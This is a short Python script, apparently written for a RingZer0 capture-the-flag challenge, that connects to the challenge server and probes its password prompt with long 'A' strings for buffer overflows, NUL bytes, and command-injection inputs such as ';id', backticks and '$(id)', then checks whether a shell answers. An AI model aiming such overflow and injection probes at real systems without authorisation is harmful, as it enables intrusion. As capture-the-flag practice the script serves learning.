#!/usr/bin/env python3
import socket
import select
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10181

def rx(s, t=0.9):
    out = b""
    deadline = time.time() + t
    while time.time() < deadline:
        r, _, _ = select.select([s], [], [], 0.08)
        if not r:
            if out:
                break
            continue
        b = s.recv(4096)
        if not b:
            break
        out += b
        if out.count(b"Rao password:>") >= 1 or b"$ " in out or b"# " in out:
            break
    return out

tests = []
for n in [8, 15, 16, 17, 24, 31, 32, 33, 40, 48, 56, 63, 64, 65, 72, 80, 96, 128]:
    tests.append((f"A{n}", b"A" * n + b"\n"))
tests += [
    ("nul-prefix", b"\x00\n"),
    ("nul-middle", b"AAAA\x00BBBB\n"),
    ("cmd-sep", b";id\n"),
    ("backtick", b"`id`\n"),
    ("subshell", b"$(id)\n"),
]

for name, payload in tests:
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        r0 = rx(s)
        s.sendall(payload)
        r1 = rx(s)
        try:
            s.sendall(b"id\n")
            r2 = rx(s)
        except Exception as exc:
            r2 = f"SENDERR {exc!r}".encode()
        print(f"=== {name} len={len(payload)-1} ===", flush=True)
        print(repr(r0 + r1 + r2), flush=True)
